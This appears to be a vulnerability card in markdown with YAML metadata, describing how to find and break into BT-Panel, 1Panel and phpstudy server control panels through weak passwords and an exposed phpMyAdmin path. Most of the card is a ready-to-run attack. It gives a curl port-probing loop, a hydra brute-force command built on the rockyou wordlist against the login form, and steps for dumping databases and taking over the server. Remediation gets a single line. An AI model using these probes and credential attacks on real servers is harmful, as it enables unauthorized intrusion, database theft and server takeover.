---
title: BT-Panel / 1Panel Panel Weak Credentials and Unauthorized Access (the Most Common Admin Backend on Black/Grey Hat Sites)
cve: none (configuration flaw)
severity: critical
cvss: 9.2
product: BT-Panel / 1Panel / phpstudy
versions: any
ports: 8888, 888, 8443, 2087, 9999
keywords: BT-Panel, bt, 1panel, panel, weak credentials, unauthorized, server
entry: :8888/<random entry> or :8888/login
verified: false
sources: compiled from public sources (configuration flaw class)
---

## Fingerprint

```
GET http://target:8888/        → BT-Panel login page / 301 to random entry
GET http://target:9999/        → 1Panel login page
Page title/logo contains BT-Panel / 1Panel
```

## Preconditions

- The panel port is exposed to the internet (black/grey hat site operators often cut corners).

## PoC

```bash
# 1) Probe the panel
for p in 8888 888 8443 2087 9999; do
  echo "== $p"; curl -s -o /dev/null -w '%{http_code}\n' --max-time 4 "http://target:$p/"
done

# 2) Default/weak credentials (BT-Panel 6.x once defaulted to admin/random, 7.x is often changed to a weak password)
hydra -l admin -P /usr/share/wordlists/rockyou.txt target http-post-form \
  '/login:username=^USER^&password=^PASS^:用户名或密码错误'

# 3) Common historical BT-Panel unauthorized access (old versions expose a directly reachable phpmyadmin directory)
curl -s -o /dev/null -w '%{http_code}\n' 'http://target:888/pma/'
# Verdict: pma returns 200 and is reachable without a password = dump the databases directly
```

## Exploitation Steps

1. First scan ports and the login page (read-only);
2. If weak credentials (10-20 common ones) fail, move on to CVEs/unauthorized access;
3. Once inside the panel you can create databases, modify files, and view cron jobs — equivalent to owning the server;
4. Evidence: panel returns 200 + successful login page (IP redacted).

## Remediation and Mitigation

- Bind the panel to the internal network only / add an IP allowlist; strong passwords + two-factor authentication; disable direct phpmyadmin access.

## References

- Official security recommendations for BT-Panel/1Panel.
